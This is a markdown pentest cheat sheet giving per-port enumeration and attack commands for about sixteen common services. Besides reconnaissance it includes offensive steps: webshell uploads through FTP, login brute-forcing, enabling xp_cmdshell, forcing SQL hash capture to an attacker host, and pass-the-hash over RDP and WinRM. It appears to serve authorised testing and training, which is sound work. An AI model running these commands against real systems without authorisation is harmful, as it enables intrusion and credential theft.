# Service enumeration — per-port playbook

[← Back to index](../README.md)

Jump to the port. For each service ask: **version → public exploit? anonymous/default creds? what does it leak?**

| Port | Service | Port | Service |
|---|---|---|---|
| 21 | [FTP](#21-ftp) | 161 | [SNMP](#161-udp-snmp) |
| 22 | [SSH](#22-ssh) | 389/636 | [LDAP](#389636-ldap) |
| 25 | [SMTP](#25-smtp) | 443 | [HTTPS](#80443-http--https) |
| 53 | [DNS](#53-dns) | 445/139 | [SMB](#139445-smb) |
| 80 | [HTTP](#80443-http--https) | 1433 | [MSSQL](#1433-mssql) |
| 88 | [Kerberos](#88-kerberos) | 3306 | [MySQL](#3306-mysql) |
| 110/143 | [POP3/IMAP](#110143-pop3--imap) | 3389 | [RDP](#3389-rdp) |
| 111 | [RPCbind/NFS](#111-rpcbind--nfs) | 5985/5986 | [WinRM](#59855986-winrm) |

---

## 21 FTP
```bash
nmap -p21 --script "ftp-anon,ftp-syst" $IP
ftp $IP            # try anonymous : anonymous  (or ftp anonymous@$IP)
# once in: binary ; ls -la ; get <file> ; put <file> (writable? maybe webshell -> web root)
wget -r ftp://anonymous:anonymous@$IP/   # mirror everything
```
Check the version in `searchsploit` (vsftpd 2.3.4 backdoor, ProFTPD mod_copy, etc.). Writable FTP + known web root = upload a webshell.

## 22 SSH
```bash
nmap -p22 -sV $IP      # version -> searchsploit (rare foothold; usually a creds target)
ssh $USER@$IP
```
- Weak creds → `hydra` (last resort). Found a **private key** elsewhere? `chmod 600 id_rsa; ssh -i id_rsa user@$IP`.
- `user@` enumeration via timing is unreliable on modern OpenSSH — don't waste time.

## 25 SMTP
```bash
nmap -p25 --script "smtp-commands,smtp-enum-users,smtp-open-relay" $IP
# user enumeration
smtp-user-enum -M VRFY -U users.txt -t $IP
nc -nv $IP 25   # VRFY root / EXPN / RCPT TO:<user>
```
Harvest valid usernames → password spraying / AD.

## 53 DNS
```bash
dig axfr @$IP $DOMAIN          # zone transfer (jackpot if allowed)
dnsrecon -d $DOMAIN -n $IP
host -t ns $DOMAIN ; host -t mx $DOMAIN
```

## 80/443 HTTP / HTTPS
See the full [web attacks](../web/web-attacks.md) page. Minimum first moves:
```bash
whatweb http://$IP ; curl -sI http://$IP           # tech + headers
# directory brute force
feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x php,txt
# vhost / subdomain brute force (add the domain to /etc/hosts first)
ffuf -u http://$IP -H "Host: FUZZ.$DOMAIN" -w subdomains.txt -fs <baseline-size>
nikto -h http://$IP
```
- View source + comments; check `/robots.txt`, `/sitemap.xml`.
- Fingerprint the CMS/version → `searchsploit`. Try default creds on any login/admin panel.
- HTTPS: check the cert (`openssl s_client -connect $IP:443`) for hostnames/emails.

## 88 Kerberos
Presence of 88 = a **Domain Controller**. Go to [AD enumeration](../active-directory/ad-enumeration.md). Enumerate users (kerbrute), then AS-REP roast / Kerberoast.
```bash
kerbrute userenum -d $DOMAIN --dc $IP users.txt
```

## 110/143 POP3 / IMAP
```bash
nmap -p110,143 -sV $IP
nc -nv $IP 110   # USER x / PASS y / LIST / RETR 1   (read mail for creds/info)
```

## 111 RPCbind / NFS
```bash
rpcinfo $IP
showmount -e $IP               # list NFS exports
mkdir /mnt/nfs; sudo mount -t nfs $IP:/export /mnt/nfs -o nolock
# no_root_squash export + SUID = privesc (see linux-privesc)
```

## 139/445 SMB
```bash
nmap -p445 --script "smb-os-discovery,smb-enum-shares,smb-enum-users,smb-vuln-*" $IP
netexec smb $IP                                 # OS, domain, signing
netexec smb $IP -u '' -p '' --shares            # null session shares
netexec smb $IP -u 'guest' -p '' --shares
smbclient -L //$IP/ -N                          # list shares (null)
smbclient //$IP/share -N                        # connect; get/put files
enum4linux-ng -A $IP                            # users, groups, shares, policy
# with creds:
netexec smb $IP -u $USER -p $PASS --shares --users --groups
```
- Check version for EternalBlue (MS17-010): `nmap -p445 --script smb-vuln-ms17-010 $IP`.
- Writable share → drop a payload or capture hashes (SCF/URL file + Responder).

## 161 (UDP) SNMP
```bash
nmap -sU -p161 --script snmp-* $IP
snmpwalk -v2c -c public $IP                      # try community 'public'/'private'
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25   # Windows users
snmpwalk -v2c -c public $IP 1.3.6.1.2.1.25.4.2.1.2  # running processes (creds in cmdline!)
onesixtyone -c communities.txt $IP               # brute community string
```
SNMP leaks processes (with passwords in args), users, installed software, network info.

## 389/636 LDAP
```bash
nmap -p389 --script "ldap-search,ldap-rootdse" $IP
ldapsearch -x -H ldap://$IP -s base namingcontexts
ldapsearch -x -H ldap://$IP -b "DC=$DOMAIN,DC=local"       # anonymous dump
netexec ldap $IP -u $USER -p $PASS --users
```
Great for user lists and sometimes `description` fields holding passwords. See [AD enum](../active-directory/ad-enumeration.md).

## 1433 MSSQL
```bash
netexec mssql $IP -u $USER -p $PASS
impacket-mssqlclient $USER:$PASS@$IP -windows-auth
# inside: enable + run commands
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
# read files / hash capture
EXEC xp_dirtree '\\$LHOST\share';     # -> Responder captures the SQL service hash
```

## 3306 MySQL
```bash
mysql -h $IP -u root -p            # try root / no pass / default
# inside: show databases; use x; show tables; select * from users;
mysql -h $IP -u root -p -e 'select @@version;'
```
Look for app creds in DB tables; check for `FILE` priv (read/write files) and UDF privesc on the local box.

## 3389 RDP
```bash
nmap -p3389 --script rdp-ntlm-info $IP      # leaks hostname/domain
xfreerdp /u:$USER /p:$PASS /v:$IP +clipboard /dynamic-resolution
# pass-the-hash RDP:
xfreerdp /u:$USER /pth:$NTHASH /v:$IP
```

## 5985/5986 WinRM
```bash
netexec winrm $IP -u $USER -p $PASS          # "(Pwn3d!)" = you can get a shell
evil-winrm -i $IP -u $USER -p $PASS
evil-winrm -i $IP -u $USER -H $NTHASH         # pass-the-hash
```
WinRM + valid creds (user in **Remote Management Users**) = instant interactive shell.
